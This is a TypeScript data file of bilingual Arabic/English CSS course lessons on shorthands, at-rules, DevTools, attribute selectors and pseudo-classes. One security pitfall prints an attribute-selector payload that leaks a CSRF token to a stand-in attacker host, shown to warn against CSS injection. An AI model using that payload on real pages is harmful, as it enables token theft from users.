import type { CourseLesson } from "@/data/course-types";

export const cssUnit1Part2: CourseLesson[] = [
  {
    slug: "getting-started-css",
    titleAr:
      "البدء العملي بـCSS: الخصائص المختصرة (`Shorthands`) و`At-Rules` و`DevTools`",
    titleEn: "Getting started with CSS: shorthands, at-rules, and DevTools",
    summaryAr:
      "كيف تكتب أوراق أنماط عملية منضبطة: فخاخ الخصائص المختصرة (`background`, `font`, `margin`), قواعد `@media` و`@supports` و`@layer`، وتصحيح الأنماط لحظيًا في لوحة `Styles` و`Computed` بـ`DevTools`.",
    summaryEn:
      "Write disciplined production stylesheets: shorthand reset traps (`background`, `font`, `margin`), `@media`/`@supports`/`@layer` at-rules, and live inspection in DevTools `Styles` and `Computed` panes.",
    duration: "60 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Learn_web_development/Core/Styling_basics/Getting_started",
    prerequisitesAr: ["إتقان أساسيات CSS ونموذج الصندوق."],
    prerequisitesEn: ["Familiarity with CSS fundamentals and the Box Model."],
    objectivesAr: [
      "فهم فخ إعادة الضبط الضمنية في الخصائص المختصرة (`Shorthand Properties`) مثل `background` و`margin`.",
      "استخدام قواعد `@` الأساسية (`@media`, `@supports`, `@layer`, `@keyframes`) لاكتشاف القدرات والتجاوب.",
      "قراءة لوحتي `Styles` و`Computed` في `DevTools` لاكتشاف القواعد المشطوبة والخصائص الموروثة.",
    ],
    objectivesEn: [
      "Avoid implicit-reset traps in CSS shorthand properties such as `background` and `margin`.",
      "Use core at-rules (`@media`, `@supports`, `@layer`, `@keyframes`) for feature queries and responsiveness.",
      "Inspect overridden declarations and inherited computed values in DevTools `Styles` and `Computed` panels.",
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "الخصائص المختصرة (`Shorthands`) وفخ «إعادة الضبط الضمنية»",
          en: "Shorthand properties and the implicit-reset trap",
        },
        paragraphs: {
          ar: [
            "تختصر خصائص مثل `margin` و`padding` و`border` و`background` و`font` عدة خصائص فرعية (`Longhands`) في سطر واحد. مثلاً: `padding: 1rem 2rem;` تعني `1rem` أعلى/أسفل و`2rem` يمين/يسار (وبأربع قيم تمشي باتجاه عقارب الساعة: أعلى → يمين → أسفل → يسار).",
            "لكن احذر **الفخ الأشهر في CSS**: أي خاصية فرعية **تحذفها** داخل الخاصية المختصرة يُعيد المتصفح ضبطها تلقائيًا إلى قيمتها الابتدائية (`Initial Value`)! فلو ضبطت `background-color: #eef4ff;` ثم كتبت لاحقًا `background: url(hero.webp);`، سيُمسح لون الخلفية إلى `transparent` فورًا! لذلك عند تغيير جانب واحد فقط، استخدم الخاصية التفصيلية (`background-image` أو `margin-block-start`).",
          ],
          en: [
            "Shorthands like `margin`, `padding`, `border`, `background`, and `font` condense multiple longhand properties into one line (four values run clockwise: top → right → bottom → left).",
            "Watch the **classic shorthand trap**: any omitted sub-property is **silently reset to its initial value**! Setting `background-color: #eef4ff;` and later declaring `background: url(hero.webp);` wipes `background-color` back to `transparent`. Use explicit longhands (`background-image`, `margin-block-start`) whenever overriding a single aspect.",
          ],
        },
        code: {
          language: "CSS",
          snippet: `/* جيد: استخدام خصائص منطقية دقيقة دون مسح غير مقصود */\n.card {\n  background-color: #eef4ff;\n  padding-block: 1rem;\n  padding-inline: 1.5rem;\n  border: 1px solid #bfdbfe;\n}\n/* ميزة Feature Query عبر @supports */\n@supports (display: grid) {\n  .course-grid { display: grid; gap: 1rem; }\n}`,
          expectedOutput: "[يظهر] بطاقة خلفية #eef4ff وحشوة 1rem×1.5rem وحد #bfdbfe\nشبكة .course-grid: display:grid وgap:1rem (إن دعمها المتصفح)",
        },
      },
      {
        title: {
          ar: "قواعد `@` (`At-Rules`) وفحص الأنماط في `DevTools`",
          en: "CSS `At-Rules` and inspecting styles in `DevTools`",
        },
        paragraphs: {
          ar: [
            "تبدأ **قواعد `@` (`At-Rules`)** برمز `@` وتوجّه سلوك CSS على مستوى أعلى: **`@media`** للتجاوب مع أبعاد الشاشة وتفضيلات المستخدم (`prefers-reduced-motion`)، و**`@supports`** لفحص دعم المتصفح لخاصية حديثة قبل تطبيقها (`Feature Query`)، و**`@keyframes`** لتعريف الحركات، و**`@layer`** لتنظيم أولوية طبقات الأنماط.",
            "عند استكشاف سبب عدم ظهور تنسيق ما، افتح `DevTools`: تبويب **`Styles`** يُظهر القواعد المطابقة مرتبة من الأعلى أولوية للأسفل مع **خط مشطوب** فوق القواعد المغلوبة وعلامة تحذير صفراء بجانب الأخطاء النحوية، بينما يُظهر تبويب **`Computed`** القيمة النهائية المحسوبة بالبكسل بعد حل الـCascade والإرث.",
          ],
          en: [
            "**At-rules** begin with `@` to steer CSS behavior: **`@media`** queries viewport dimensions and user preferences (`prefers-reduced-motion`), **`@supports`** tests browser feature support (`Feature Queries`), **`@keyframes`** defines animations, and **`@layer`** manages cascade layers.",
            "When debugging styles in `DevTools`, **`Styles`** lists matched rules in descending precedence (striking through overridden rules and flagging invalid declarations), while **`Computed`** reveals the final resolved pixel and color values.",
          ],
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "استخدام @import داخل ملفات CSS في الإنتاج",
          en: "Chaining @import inside production CSS files",
        },
        body: {
          ar: "استدعاء `@import url('other.css');` داخل ملف CSS يجبر المتصفح على تنزيل الملفات **بالتسلسل واحدًا تلو الآخر** (`Network Waterfall`) فيبطّئ ظهور الصفحة! استخدم `<link rel=\"stylesheet\">` متوازيًا أو أدوات التجميع (`Bundlers`).",
          en: "`@import` inside CSS forces sequential waterfall downloads, delaying first paint. Load stylesheets via parallel `<link>` tags or a build-time bundler.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "إصلاح خطأ الخاصية المختصرة `background` وإضافة `@supports`",
          en: "Fix an accidental `background` shorthand reset and add `@supports`",
        },
        prompt: {
          ar: "أصلح القاعدة التي تمسح لون خلفية `.panel`، وأضف كتلة `@supports (backdrop-filter: blur(8px))` تطبّق تأثيرًا شفافًا للمتصفحات الداعمة فقط.",
          en: "Fix a rule that accidentally wipes `.panel`'s background color, and wrap a `backdrop-filter` enhancement inside `@supports`.",
        },
        hint: {
          ar: "استبدل `background` بـ`background-image` أو اجمع اللون والتدرج داخل التصريح نفسه.",
          en: "Use `background-image` instead of overwriting with the `background` shorthand.",
        },
        solution: {
          language: "CSS",
          code: ".panel {\n  background-color: #eef4ff;\n  background-image: linear-gradient(135deg, rgba(37, 99, 235, 0.08), transparent);\n  border: 1px solid #bfdbfe;\n  border-radius: 10px;\n  padding: 1rem;\n}\n@supports (backdrop-filter: blur(8px)) {\n  .panel {\n    backdrop-filter: blur(8px);\n  }\n}",
          explanation: {
            ar: "يبقى `background-color` محفوظًا تحت التدرج الشفاف، ويُطبّق `backdrop-filter` فقط حيث يدعمه المتصفح.",
            en: "`background-color` stays intact beneath the gradient, and `backdrop-filter` applies progressively only on supporting browsers.",
          },
        },
      },
    ],
    takeawaysAr: [
      "الخصائص المختصرة (`Shorthands`) تُعيد ضبط أي خاصية فرعية محذوفة إلى قيمتها الابتدائية.",
      "تجنّب `@import` المتسلسل في الإنتاج؛ واستخدم `@supports` للتحسين التدريجي الآمن.",
      "لوحتا `Styles` و`Computed` في `DevTools` هما أداتاك الأساسيتان لتتبع أي تعارض.",
    ],
    takeawaysEn: [
      "Shorthands reset omitted sub-properties back to their initial values.",
      "Avoid production CSS `@import` waterfalls; use `@supports` for safe progressive enhancement.",
      "DevTools `Styles` and `Computed` panels immediately reveal overridden rules and final values.",
    ],
    code: "/* جرّب التعديل وشاهد المعاينة مباشرةً في تبويب HTML */\n.card {\n  background-color: #eef4ff;\n  border: 1px solid #93c5fd;\n  border-radius: 12px;\n  padding-block: 1rem;\n  padding-inline: 1.5rem;\n}\n.primary {\n  background-color: #2563eb;\n  color: #ffffff;\n  border: none;\n  border-radius: 8px;\n  padding: 0.5rem 1rem;\n}",
    quiz: [
      {
        questionAr:
          "ما الذي يحدث عند كتابة `background-color: #eef4ff;` ثم في سطر لاحق `background: linear-gradient(transparent, rgba(0,0,0,0.05));`؟",
        questionEn:
          "What happens if you declare `background-color: #eef4ff;` followed by `background: linear-gradient(transparent, rgba(0,0,0,0.05));`?",
        optionsAr: [
          "يبقى اللون `#eef4ff` كما هو أسفل التدرج",
          "تعيد الخاصية المختصرة `background` ضبط `background-color` إلى `transparent` فتُمسح الخلفية الزرقاء!",
          "يتعطل التدرج بالكامل",
          "يُطبّق اللونان بالتناوب",
        ],
        optionsEn: [
          "`#eef4ff` remains intact beneath the gradient",
          "The `background` shorthand resets omitted `background-color` back to `transparent`, wiping the blue tint!",
          "The gradient fails to parse",
          "Both colors alternate",
        ],
        answer: 1,
        explanationAr:
          "الخصائص المختصرة تمسح أي خاصية فرعية غير مذكورة وتعيدها لقيمتها الابتدائية؛ الحل استخدام `background-image`.",
        explanationEn:
          "Shorthands implicitly reset omitted longhands to initial values; use `background-image` to preserve `background-color`.",
      },
      {
        questionAr:
          "ما الترتيب القياسي للقيم الأربع في `margin: 10px 20px 30px 40px;`؟",
        questionEn:
          "In what order do the four values in `margin: 10px 20px 30px 40px;` apply?",
        optionsAr: [
          "يسار → يمين → أعلى → أسفل",
          "أعلى → يمين → أسفل → يسار (باتجاه عقارب الساعة)",
          "أعلى → أسفل → يمين → يسار",
          "يمين → أعلى → يسار → أسفل",
        ],
        optionsEn: [
          "Left → Right → Top → Bottom",
          "Top → Right → Bottom → Left (clockwise)",
          "Top → Bottom → Right → Left",
          "Right → Top → Left → Bottom",
        ],
        answer: 1,
        explanationAr:
          "القيم الأربع في CSS الفيزيائية تمشي دائمًا مع عقارب الساعة بدءًا من الأعلى (`TRBL`).",
        explanationEn:
          "Four-value physical shorthands always follow clockwise order: Top, Right, Bottom, Left.",
      },
      {
        questionAr:
          "لماذا يُنصح بتجنب `@import` داخل ملفات CSS في مواقع الإنتاج؟",
        questionEn:
          "Why should CSS `@import` chains be avoided in production stylesheets?",
        optionsAr: [
          "لأنها لا تدعم الألوان",
          "لأنها تُحمّل الملفات بالتسلسل واحدًا بعد الآخر فتؤخر بناء CSSOM وظهور الصفحة",
          "لأنها محظورة في HTTPS",
          "لأنها تلغي `border-box`",
        ],
        optionsEn: [
          "It does not support color declarations",
          "It creates sequential download waterfalls that delay CSSOM construction and first paint",
          "It is blocked over HTTPS",
          "It disables `border-box`",
        ],
        answer: 1,
        explanationAr:
          "لا يكتشف المتصفح الملف المستورد بـ`@import` إلا بعد تنزيل وتحليل الملف الأب، مما يضيف رحلات شبكة متسلسلة.",
        explanationEn:
          "Browsers cannot discover `@import` targets until the parent CSS downloads and parses, introducing blocking round trips.",
      },
      {
        questionAr: "ما الغرض من قاعدة `@supports (display: subgrid)` في CSS؟",
        questionEn:
          "What is the purpose of `@supports (display: subgrid)` in CSS?",
        optionsAr: [
          "إجبار المتصفحات القديمة على تنزيل إضافة",
          "التحقق من دعم المتصفح للخاصية وتطبيق الكتلة الداخلية فقط إن كانت مدعومة (`Feature Query`)",
          "اختبار عرض الشاشة بالبكسل",
          "تعريف حركة متكررة",
        ],
        optionsEn: [
          "Force older browsers to install a plugin",
          "Query browser support and apply the inner rules only when the feature is supported (`Feature Query`)",
          "Measure viewport width in pixels",
          "Define a repeating keyframe animation",
        ],
        answer: 1,
        explanationAr:
          "`@supports` هي استعلامات ميزات (`Feature Queries`) تمكّن التحسين التدريجي بأمان ودون JavaScript.",
        explanationEn:
          "`@supports` feature queries allow clean progressive enhancement in pure CSS.",
      },
    ],
  },
  {
    slug: "attribute-selectors",
    titleAr: "محددات السمات المتقدمة (`Attribute Selectors`) ومطابقة الأنماط",
    titleEn: "Advanced CSS Attribute Selectors and pattern matching",
    summaryAr:
      "استهداف العناصر بدقة بالغة من سمات HTML وحدها دون إغراق الشيفرة بفئات إضافية: معاملات المطابقة السبعة (`=`, `~=`, `|=`, `^=`, `$=`, `*=`), ومُعدّلات حساسية الأحرف `i` و`s`، وربطها بحالات `ARIA` و`data-*`.",
    summaryEn:
      "Target elements purely from HTML semantics and state without extra classes: all seven matching operators (`=`, `~=`, `|=`, `^=`, `$=`, `*=`), case flags `i`/`s`, and `ARIA`/`data-*` state styling.",
    duration: "55 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Learn_web_development/Core/Styling_basics/Attribute_selectors",
    prerequisitesAr: [
      "إتقان محددات CSS الأساسية وسمات `ARIA` و`data-*` في HTML.",
    ],
    prerequisitesEn: [
      "Mastery of basic selectors, `ARIA`, and `data-*` attributes.",
    ],
    objectivesAr: [
      "تطبيق جميع معاملات محددات السمات السبعة بدقة (`[attr]`, `=`, `~=`, `|=`, `^=`, `$=`, `*=`).",
      "التحكم بحساسية حالة الأحرف باستخدام الراية `i` (غير حساس) و`s` (حساس).",
      'توحيد حالة الإتاحة والتنسيق عبر استهداف سمات `ARIA` مثل `[aria-expanded="true"]` و`[aria-current="page"]` و`[aria-invalid="true"]`.',
    ],
    objectivesEn: [
      "Apply all seven attribute selector operators accurately (`[attr]`, `=`, `~=`, `|=`, `^=`, `$=`, `*=`).",
      "Control case matching using the `i` (insensitive) and `s` (sensitive) flags.",
      'Keep accessibility and visuals in sync by styling `ARIA` states (`[aria-expanded="true"]`, `[aria-current="page"]`, `[aria-invalid="true"]`).',
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "معاملات مطابقة السمات السبعة ومُعدّلات الأحرف `i` و`s`",
          en: "All seven attribute operators and case flags `i` / `s`",
        },
        paragraphs: {
          ar: [
            'تحمل محددات السمات نفس وزن الفئة تمامًا **`(0, 1, 0)`**. وتتيح مطابقة وجود السمة أو قيمتها أو جزء منها دون تلويث HTML بفئات زائدة. إضافة الراية **`i`** قبل `]` مثل `a[href$=".pdf" i]` تجعل المطابقة غير حساسة لحالة الأحرف (فتطابق `.pdf` و`.PDF` معًا!).',
            'من أرقى ممارسات هندسة الواجهات **ربط التنسيق مباشرةً بحالات الإتاحة `ARIA`**: بدل إضافة فئة `.is-active` ونسيان تحديث `aria-current="page"`، نسّق الرابط بـ`a[aria-current="page"]` ونسّق حقل الخطأ بـ`input[aria-invalid="true"]`؛ هكذا يصبح **المظهر الصحيح مستحيلًا دون الإتاحة الصحيحة**!',
          ],
          en: [
            'Attribute selectors carry the exact same specificity as a class **`(0, 1, 0)`**. Appending the **`i`** flag before `]` (e.g., `a[href$=".pdf" i]`) performs case-insensitive matching (catching both `.pdf` and `.PDF`).',
            'A hallmark of senior UI engineering is **styling directly from ARIA state**: target `a[aria-current="page"]`, `button[aria-expanded="true"]`, and `input[aria-invalid="true"]` so visual state and screen-reader state can never drift out of sync.',
          ],
        },
        table: {
          title: {
            ar: "المرجع الكامل لمعاملات محددات السمات في CSS",
            en: "Complete reference of CSS attribute selector operators",
          },
          headers: {
            ar: ["المعامل", "المعنى", "مثال عملي"],
            en: ["Operator", "Meaning", "Practical example"],
          },
          rows: [
            {
              cellsAr: [
                "`[attr]`",
                "وجود السمة بأي قيمة",
                "`input[required]`، `button[disabled]`",
              ],
              cellsEn: [
                "`[attr]`",
                "Attribute is present",
                "`input[required]`, `button[disabled]`",
              ],
            },
            {
              cellsAr: [
                '`[attr="val"]`',
                "تطابق تام للقيمة",
                '`[aria-current="page"]`، `[type="email"]`',
              ],
              cellsEn: [
                '`[attr="val"]`',
                "Exact value match",
                '`[aria-current="page"]`, `[type="email"]`',
              ],
            },
            {
              cellsAr: [
                '`[attr^="val"]`',
                "تبدأ القيمة بـ`val` (Prefix)",
                '`a[href^="https://"]`، `a[href^="mailto:"]`',
              ],
              cellsEn: [
                '`[attr^="val"]`',
                "Value starts with `val`",
                '`a[href^="https://"]`, `a[href^="mailto:"]`',
              ],
            },
            {
              cellsAr: [
                '`[attr$="val"]`',
                "تنتهي القيمة بـ`val` (Suffix)",
                '`a[href$=".pdf" i]`',
              ],
              cellsEn: [
                '`[attr$="val"]`',
                "Value ends with `val`",
                '`a[href$=".pdf" i]`',
              ],
            },
            {
              cellsAr: [
                '`[attr*="val"]`',
                "تحتوي على النص الفرعي `val`",
                '`a[href*="sanad.academy"]`',
              ],
              cellsEn: [
                '`[attr*="val"]`',
                "Value contains substring `val`",
                '`a[href*="sanad.academy"]`',
              ],
            },
            {
              cellsAr: [
                '`[attr~="val"]`',
                "كلمة كاملة ضمن قائمة مفصولة بمسافات",
                '`[rel~="noopener"]`',
              ],
              cellsEn: [
                '`[attr~="val"]`',
                "Whole word in space-separated list",
                '`[rel~="noopener"]`',
              ],
            },
            {
              cellsAr: [
                '`[attr|="val"]`',
                "تطابق `val` أو تبدأ بـ`val-` (للغات)",
                '`html[lang|="ar"]` (تطابق `ar` و`ar-YE` و`ar-SA`)',
              ],
              cellsEn: [
                '`[attr|="val"]`',
                "Exact `val` or `val-` prefix (languages)",
                '`html[lang|="ar"]` (matches `ar`, `ar-YE`, `ar-SA`)',
              ],
            },
          ],
        },
      },
    ],
    pitfalls: [
      {
        kind: "security",
        title: {
          ar: "ملاحظة أمنية متقدمة: هجمات تسريب البيانات عبر محددات السمات (`CSS Exfiltration`)",
          en: "Advanced security note: CSS attribute-selector data exfiltration",
        },
        body: {
          ar: 'إذا سُمح لمستخدم غير موثوق بحقن شيفرة CSS عشوائية في صفحتك، فيمكنه استخدام `input[name="csrf"][value^="a"] { background: url(https://attacker.test/?c=a); }` لتخمين قيم الحقول حرفًا بحرف! لذلك **لا تسمح أبدًا بحقن CSS غير موثوقة** وطبّق ترويسة `CSP style-src` صارمة.',
          en: 'If untrusted users can inject arbitrary CSS, selectors like `input[name="csrf"][value^="a"] { background: url(https://evil.test/?c=a); }` can leak secret tokens character by character. Never allow untrusted CSS injection and enforce a strict `CSP style-src`.',
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تنسيق الروابط الخارجية والحقول الإلزامية واللغة باستخدام محددات السمات",
          en: "Style external links, required inputs, and language attributes with attribute selectors",
        },
        prompt: {
          ar: 'اكتب قواعد CSS تميز الروابط التي تبدأ بـ`https://` بلون أزرق، وتضيف حدًا برتقاليًا لبداية حقول `[required]`، وتضبط `direction: ltr` لحقول `[type="email"]`.',
          en: 'Write CSS highlighting `https://` links in blue, adding a logical start accent border to `[required]` inputs, and forcing `direction: ltr` on `[type="email"]`.',
        },
        hint: {
          ar: "استخدم `^=` لبداية الرابط و`border-inline-start` ليظهر الحد في الجهة الصحيحة في RTL وLTR.",
          en: "Use `^=` for prefix matching and `border-inline-start` for RTL/LTR symmetry.",
        },
        solution: {
          language: "CSS",
          code: 'a[href^="https://"] {\n  color: #1d4ed8;\n  font-weight: 700;\n}\ninput[required] {\n  border-inline-start: 4px solid #f59e0b;\n  padding: 0.45rem 0.65rem;\n}\ninput[type="email"] {\n  direction: ltr;\n}',
          explanation: {
            ar: "كل تنسيق يرتبط مباشرةً بدلالة HTML دون إضافة فئة واحدة زائدة.",
            en: "Every style derives directly from native HTML attributes with zero redundant classes.",
          },
        },
      },
    ],
    takeawaysAr: [
      "تملك محددات السمات نفس أولوية الفئة `(0, 1, 0)` وتدعم 7 معاملات مطابقة + راية `i` لتجاهل حالة الأحرف.",
      'استهداف سمات `ARIA` (`[aria-current="page"]`, `[aria-invalid="true"]`) يوحّد الإتاحة مع المظهر تلقائيًا.',
      "منع حقن CSS غير الموثوقة يحمي من هجمات استخراج القيم عبر محددات السمات.",
    ],
    takeawaysEn: [
      "Attribute selectors match class specificity `(0, 1, 0)` and support 7 operators plus the `i` case-insensitive flag.",
      "Styling `ARIA` attributes directly keeps visual and assistive states locked in sync.",
      "Blocking untrusted CSS injection prevents attribute-selector exfiltration attacks.",
    ],
    code: 'a[href^="https://"] {\n  color: #1d4ed8;\n  text-decoration-thickness: 2px;\n}\ninput[required] {\n  border: 1px solid #cbd5e1;\n  border-inline-start: 4px solid #f59e0b;\n  padding: 0.45rem 0.65rem;\n  border-radius: 6px;\n}\n.card {\n  border: 1px solid #dbe3ef;\n  border-radius: 10px;\n  padding: 1rem;\n}',
    quiz: [
      {
        questionAr:
          'أي محدد يطابق عنصر `<html>` يحمل `lang="ar"` أو `lang="ar-YE"` أو `lang="ar-EG"` معًا؟',
        questionEn:
          'Which selector matches `<html>` with `lang="ar"`, `lang="ar-YE"`, or `lang="ar-EG"`?',
        optionsAr: [
          '`html[lang="ar"]`',
          '`html[lang|="ar"]`',
          '`html[lang$="ar"]`',
          '`html[lang~="ar"]`',
        ],
        optionsEn: [
          '`html[lang="ar"]`',
          '`html[lang|="ar"]`',
          '`html[lang$="ar"]`',
          '`html[lang~="ar"]`',
        ],
        answer: 1,
        explanationAr:
          "المعامل `|=` صُمم خصيصًا للرموز المفصولة بشرطة مثل رموز اللغات؛ فيطابق `ar` بالضبط أو `ar-` متبوعة بلهجة.",
        explanationEn:
          "The `|=` operator matches either the exact value or the value immediately followed by a hyphen (`ar-`).",
      },
      {
        questionAr: 'ماذا تفعل الراية `i` في `a[href$=".pdf" i]`؟',
        questionEn: 'What does the `i` flag do in `a[href$=".pdf" i]`?',
        optionsAr: [
          "تجعل النص مائلًا (`italic`)",
          "تجعل المطابقة غير حساسة لحالة الأحرف (تطابق `.pdf` و`.PDF` و`.Pdf`)",
          "تفعّل وضع `!important`",
          "تقتصر على الروابط الداخلية فقط",
        ],
        optionsEn: [
          "Makes the link italic",
          "Makes value matching case-insensitive (matches `.pdf`, `.PDF`, `.Pdf`)",
          "Marks the rule `!important`",
          "Restricts matching to internal links",
        ],
        answer: 1,
        explanationAr:
          "الراية `i` تعني `case-insensitive` في محددات السمات الحديثة.",
        explanationEn:
          "The `i` flag enables case-insensitive attribute matching.",
      },
      {
        questionAr:
          'ما الفائدة المعمارية من تنسيق الرابط النشط عبر `a[aria-current="page"]` بدل `.active` فقط؟',
        questionEn:
          'What is the engineering advantage of styling the active nav link via `a[aria-current="page"]` instead of `.active` alone?',
        optionsAr: [
          "يرفع الأولوية إلى مستوى `#id`",
          'يضمن عدم نسيان سمة الإتاحة `aria-current="page"` لأن التصميم البصري يعتمد على وجودها نفسه',
          "يخفي الرابط عن الفأرة",
          "يقلل عدد طلبات الشبكة",
        ],
        optionsEn: [
          "Boosts specificity to `#id` level",
          'Guarantees accessibility stays accurate because the visual active styling literally requires `aria-current="page"`',
          "Disables mouse clicks",
          "Reduces network requests",
        ],
        answer: 1,
        explanationAr:
          "ربط CSS بسمات ARIA يحوّل الإتاحة إلى جزء لا يتجزأ من مظهر المكون.",
        explanationEn:
          "Driving visuals directly from ARIA attributes makes accessible markup a built-in precondition of correct styling.",
      },
      {
        questionAr:
          'ما وزن الأولوية (`Specificity`) لمحدد السمة `input[type="email"]`؟',
        questionEn: 'What is the specificity of `input[type="email"]`?',
        optionsAr: ["`(1, 0, 1)`", "`(0, 1, 1)`", "`(0, 0, 2)`", "`(0, 2, 0)`"],
        optionsEn: ["`(1, 0, 1)`", "`(0, 1, 1)`", "`(0, 0, 2)`", "`(0, 2, 0)`"],
        answer: 1,
        explanationAr:
          'محدد السمة `[type="email"]` وزنه `(0, 1, 0)` وعنصر `input` وزنه `(0, 0, 1)` → المجموع `(0, 1, 1)`. أما (0, 0, 2) فيعامل محدد السمة كعنصر ثانٍ وهو في خانة الفئات.',
        explanationEn:
          "One attribute selector `(0, 1, 0)` plus one type selector `(0, 0, 1)` = `(0, 1, 1)`. (0, 0, 2) wrongly counts the attribute selector as a second element; it belongs to the class column.",
      },
    ],
  },
  {
    slug: "pseudo-classes-elements",
    titleAr:
      "الفئات الزائفة (`Pseudo-classes`) والعناصر الزائفة (`Pseudo-elements`) و`:has()`",
    titleEn:
      "Pseudo-classes, pseudo-elements, and the `:has()` relational selector",
    summaryAr:
      "تنسيق الحالات التفاعلية والهيكلية دون JavaScript: `:hover` و`:focus-visible` و`:nth-child()` و`:not()` والمحدد الأبوي الثوري `:has()`، مقابل العناصر المولّدة `::before` و`::after` و`::marker` و`::selection`.",
    summaryEn:
      "Style interactive and structural states in pure CSS: `:hover`, `:focus-visible`, `:nth-child()`, `:not()`, and the parent-matching `:has()` selector, vs. generated `::before`, `::after`, `::marker`, and `::selection`.",
    duration: "60 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Learn_web_development/Core/Styling_basics/Pseudo_classes_and_elements",
    prerequisitesAr: [
      "إتقان المحددات والأولوية (`Specificity`) وقواعد الإتاحة.",
    ],
    prerequisitesEn: [
      "Mastery of selectors, specificity, and accessibility basics.",
    ],
    objectivesAr: [
      "التمييز الصارم بين الفئة الزائفة بنقطتين واحدة (`:hover`، وزن `(0,1,0)`) والعنصر الزائف بنقطتين مزدوجتين (`::before`، وزن `(0,0,1)`).",
      "تطبيق `:focus-visible` لحلقات تركيز نظيفة للوحة المفاتيح، وفهم ترتيب روابط `LVHA` (`:link`, `:visited`, `:hover`, `:active`).",
      "تسخير المحدد العلائقي الحديث **`:has()`** لتنسيق عنصر أب استنادًا إلى حالة أو وجود عنصر ابن (مثل بطاقة تحتوي صورة أو حقل به خطأ).",
      'تجنّب وضع محتوى أساسي في `::before`/`::after` وتقديم بديل نصي فارغ عند الضرورة (`content: "★" / ""`).',
    ],
    objectivesEn: [
      "Distinguish single-colon pseudo-classes (`:hover`, weight `(0,1,0)`) from double-colon pseudo-elements (`::before`, weight `(0,0,1)`).",
      "Use `:focus-visible` for crisp keyboard focus indicators and respect `LVHA` link state order.",
      "Harness modern **`:has()`** to style parent containers based on child presence or state (e.g., invalid input or checked box).",
      'Keep essential content out of `::before`/`::after` and supply empty alt text (`content: "★" / ""`) for decorative glyphs.',
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "الفئات الزائفة (`:`) مقابل العناصر الزائفة (`::`) وقوة `:has()`",
          en: "Pseudo-classes (`:`) vs. pseudo-elements (`::`) and `:has()`",
        },
        paragraphs: {
          ar: [
            "تصف **الفئة الزائفة (`Pseudo-class`)** حالةً ديناميكية أو موقعًا بنيويًا لعنصر موجود فعلًا (`:hover`, `:focus-visible`, `:checked`, `:disabled`, `:nth-child(2n)`, `:user-invalid`)، وتُكتب بنقطتين واحدة `:` ووزنها `(0, 1, 0)`. أما **العنصر الزائف (`Pseudo-element`)** فيستهدف جزءًا فرعيًا أو صندوقًا مولّدًا داخل العنصر (`::before`, `::after`, `::first-line`, `::placeholder`, `::selection`, `::marker`, `::backdrop`)، ويُكتب بنقطتين مزدوجتين `::` ووزنه `(0, 0, 1)`.",
            "يُعد المحدد العلائقي **`:has()`** أحد أعظم إضافات CSS الحديثة (ويُلقّب بـ«محدد الأب»): يسمح مثلًا بتلوين حدود `.panel` بالكامل بالأحمر عندما يحتوي داخله على حقل غير صالح: `.panel:has(input:invalid)`، أو تغيير تخطيط بطاقة فقط إذا احتوت على صورة: `.card:has(img)` — كل ذلك بـCSS صافية بلا سطر JavaScript!",
          ],
          en: [
            "A **pseudo-class** (`:`, weight `(0, 1, 0)`) matches an existing element's state or position (`:hover`, `:focus-visible`, `:checked`, `:disabled`, `:nth-child(2n)`, `:user-invalid`). A **pseudo-element** (`::`, weight `(0, 0, 1)`) styles a sub-part or generated box (`::before`, `::after`, `::first-line`, `::selection`, `::marker`, `::backdrop`).",
            "Modern **`:has()`**—often called the parent selector—lets containers respond to descendants in pure CSS: `.panel:has(input:invalid)` highlights an entire form group when an input is invalid, and `.card:has(img)` adapts card layout only when an image exists.",
          ],
        },
        table: {
          title: {
            ar: "أهم الفئات والعناصر الزائفة الحديثة في CSS",
            en: "Essential modern CSS pseudo-classes and pseudo-elements",
          },
          headers: {
            ar: ["المحدد", "النوع", "الاستخدام العملي"],
            en: ["Selector", "Kind", "Practical usage"],
          },
          rows: [
            {
              cellsAr: [
                "`:focus-visible`",
                "فئة زائفة",
                "إظهار حلقة التركيز للوحة المفاتيح دون نقرات الفأرة.",
              ],
              cellsEn: [
                "`:focus-visible`",
                "Pseudo-class",
                "Keyboard focus rings without distracting mouse clicks.",
              ],
            },
            {
              cellsAr: [
                "`:user-invalid`",
                "فئة زائفة",
                "تنسيق الحقل الخاطئ **بعد** تفاعل المستخدم معه فقط (لا قبل الكتابة!).",
              ],
              cellsEn: [
                "`:user-invalid`",
                "Pseudo-class",
                "Style invalid inputs only **after** user interaction.",
              ],
            },
            {
              cellsAr: [
                "`:has(...)`",
                "فئة زائفة علائقية",
                "تنسيق عنصر أب استنادًا لحالة أو وجود أبنائه.",
              ],
              cellsEn: [
                "`:has(...)`",
                "Relational pseudo-class",
                "Style a parent based on descendant state or presence.",
              ],
            },
            {
              cellsAr: [
                "`::before` / `::after`",
                "عنصر زائف",
                "زخرفة بصرية مولّدة (تتطلب خاصية `content`، ولا تعمل على العناصر الفارغة مثل `<img>`).",
              ],
              cellsEn: [
                "`::before` / `::after`",
                "Pseudo-element",
                "Decorative generated boxes (require `content`; unavailable on void elements like `<img>`).",
              ],
            },
            {
              cellsAr: [
                "`::selection` / `::marker`",
                "عنصر زائف",
                "تلوين النص المظلّل بالفأرة، أو تلوين نقاط وأرقام القوائم.",
              ],
              cellsEn: [
                "`::selection` / `::marker`",
                "Pseudo-element",
                "Style highlighted text selection or list bullet/number markers.",
              ],
            },
          ],
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "وضع رموز زخرفية في ::before دون إخفائها عن قارئ الشاشة",
          en: "Putting decorative symbols in ::before without empty alt text",
        },
        body: {
          ar: 'تقوم بعض قارئات الشاشة بقراءة محتوى `::before` مثل `content: "★"` بصوت عالٍ! في CSS الحديثة أضف نصًا بديلًا فارغًا بعد شرطة مائلة: `content: "★" / "";` ليُعرض بصريًا فقط دون إزعاج صوتي.',
          en: 'Some screen readers announce `::before` strings like `content: "★"`. In modern CSS, supply empty alt text after a slash—`content: "★" / "";`—so decorative glyphs stay silent.',
        },
      },
    ],
    exercises: [
